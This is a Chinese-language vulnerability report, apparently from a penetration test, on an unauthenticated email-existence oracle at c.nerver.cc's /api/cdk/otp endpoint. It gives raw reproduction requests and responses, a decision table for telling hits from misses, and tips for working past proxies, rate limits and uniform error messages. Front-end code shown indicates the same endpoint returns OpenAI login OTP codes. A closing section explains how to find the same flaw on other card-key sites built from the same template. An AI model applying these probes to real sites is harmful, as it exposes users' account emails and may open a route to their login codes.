# c.nerver.cc GET /api/cdk/otp —— 零鉴权邮箱存在性枚举

## 1. 结论与边界

- **成立的部分**：GET `https://c.nerver.cc/api/cdk/otp` 匿名可达，`email` 分支对「该邮箱是否在服务端记录中」返回可区分文案 → 未鉴权邮箱存在性 oracle，可批量探测站内 GPT 账号的登录邮箱。
- **未验证的部分**：未取得真实 OTP 值。手头没有任何站内真实邮箱样本（`/api/public/runtime` 显示 `stock_available=0`），只验证了存在性差分，**不宣称已读取验证码**。
- **为什么仍按 medium**：未鉴权 + 可批量 + 探测结果直指「站内 GPT 账号登录邮箱」这一高价值数据集；且同一接口按前端设计就是二次验证码读取入口。完整危害依赖一个真实邮箱样本，故不定 high。

## 2. 前置条件

- 目标可达 `https://c.nerver.cc`（HTTP/2，Caddy → Express）。
- 零账号 / 零 Cookie / 零 Authorization / 零令牌；普通 Chrome UA 即可。
- 直连（`--noproxy '*'`），避免代理改写响应造成假阴性。

## 3. 复现步骤（2026-11-11 实测原始请求/响应）

### 3.1 端点自曝三种入参，且均无鉴权

```http
GET /api/cdk/otp HTTP/2
Host: c.nerver.cc
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
```
```
HTTP/2 400, content-length: 75
{"success":false,"message":"需提供 cdk / imap_key / email 任一参数"}
```

### 3.2 email 分支：不存在 → 专属文案（存在性差分）

```http
GET /api/cdk/otp?email=probe-nonexistent-9f2a7c@example.com HTTP/2
Host: c.nerver.cc
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
```
```
HTTP/2 404, content-length: 60
{"success":false,"message":"该邮箱不在系统记录中"}
```

### 3.3 相邻分支各有独立错误语义（排除「统一兜底文案」的解释）

```http
GET /api/cdk/otp?imap_key=probe123 HTTP/2
Host: c.nerver.cc
```
```
HTTP/2 404, content-length: 45
{"success":false,"message":"IMAP KEY 无效"}
```

```http
GET /api/cdk/otp?cdk=TEST-CDK-0001 HTTP/2
Host: c.nerver.cc
```
```
HTTP/2 404, content-length: 48
{"success":false,"message":"激活码不存在"}
```

三条分支各自独立的错误文案说明服务端确实按参数去查了内部记录，而不是统一兜底 —— 这是本结论成立的关键对照。

### 3.4 同站负控：其它查询口不泄露「记录是否存在」

```http
GET /api/public/redeem-status?cdk=TEST-CDK-0001 HTTP/2
Host: c.nerver.cc
```
```
HTTP/2 200, content-length: 61
{"success":true,"status":"invalid","message":"CDK 不存在"}
```

```http
POST /api/verify-cdk {"cdk":"ABCD-EFGH-IJKL-MNOP"}
```
```
HTTP/2 403, content-length: 40
{"success":false,"message":"无效 CDK"}
```

两处均只返回固定文案，不提供「记录是否存在」之外的语义，反衬 `otp` 的 email 分支确属信息泄露。

## 4. 前端证据：该接口的设计用途

根页 `https://c.nerver.cc/` 内联脚本（113881B）第 1147 行：

```js
const resp = await fetch(`/api/cdk/otp?email=${encodeURIComponent(email)}`);
```

页面文案：「邮箱 OTP 板块: 输入邮箱 + IMAP Key 实时拉取 OpenAI 验证码」；
输入框 placeholder：「GPT 账号邮箱 (例如 xxx@hotmail.com)」；
成功分支渲染 `data.code` 并自动复制到剪贴板（第 630 行同法用 `?cdk=` 取绑定邮箱验证码）。

→ 该接口的设计语义 = 「给定邮箱，服务端用其托管 IMAP 去读该邮箱最新的一封 OpenAI 验证码并明文回显 code」。
因此存在性枚举命中后，同一接口按设计即为该账号的登录取码入口。

## 5. 判据速查

| 请求 | 状态/长度 | 含义 |
|---|---|---|
| `/api/cdk/otp`（无参） | 400 / 75B | 端点匿名可达，自曝 cdk / imap_key / email 三入参 |
| `/api/cdk/otp?email=<不存在>` | 404 / 60B「该邮箱不在系统记录中」 | 阴性基线（-**先做这发**，确定不是统一文案） |
| `/api/cdk/otp?email=<疑似存在>` | 非上述 404 文案（如 200 / hasCode 分支） | 存在性命中候选，需人工确认 |
| `/api/cdk/otp?imap_key=<x>` | 404 / 45B「IMAP KEY 无效」 | 分支独立，证明按参数查库 |
| `/api/cdk/otp?cdk=<x>` | 404 / 48B「激活码不存在」 | 分支独立 |
| `/api/public/redeem-status?cdk=<x>` | 200 / 61B「CDK 不存在」 | 同站负控，不泄露存在性 |

## 6. 证伪条件（拿到真实样本时怎么推翻/坐实）

- 若对一个**已确认存在于系统内**的邮箱（从后台/订单/兑换结果中取得的成品号邮箱）调用 `?email=` 仍返回「该邮箱不在系统记录中」→ **存在性差分不成立**，本条降级为误报。
- 若对该真实邮箱返回 `{"success":true,"hasCode":false}`（无新邮件）而非 `{"success":true,"hasCode":true,"code":"XXXXXX"}` → **「可读取验证码」不成立**，仅剩存在性枚举。
- 两项本次均未执行，故结论严格限定在「未鉴权邮箱存在性枚举」。

## 7. 失败时的常见原因

- 返回 200 大页面 / HTML：被 CDN/WAF 挑战页接管，或域名已换后端 → 先看 `content-type`、`Server` 头与根页指纹。
- 所有邮箱都回同一句「不在系统记录中」：要么站内确实无可比对样本，要么该分支已被改成统一文案 → 换 email 大小写/plus 别名/子域再试。
- 走代理后全阴性或 curl 000：代理改写了请求/TLS → 改 `--noproxy '*'` 直连。
- 批量触发 IP 限频（同站源站侧有按 IP 的 429 机制）→ 串行、间隔 ≥1s，仅用保留域（example.com/example.org）做阴性探针，不要打真实用户邮箱。

## 8. 复用提示

- 同源/同模板的卡密代充站，先在前端内联脚本或 `app.js` 里 grep `/api/cdk/otp`、`imap_key`、`hasCode`，确认该参数族存在。
- 这套「多分支各自独立错误文案」的判定法（同一控制器按参数走不同业务分支）可迁移到其它以邮件/卡密为凭据的自研后端：**先做无参探针拿参数名 → 再做不存在值拿阴性基线 → 最后做相邻分支对照排除兜底**，比单发 404 可信得多。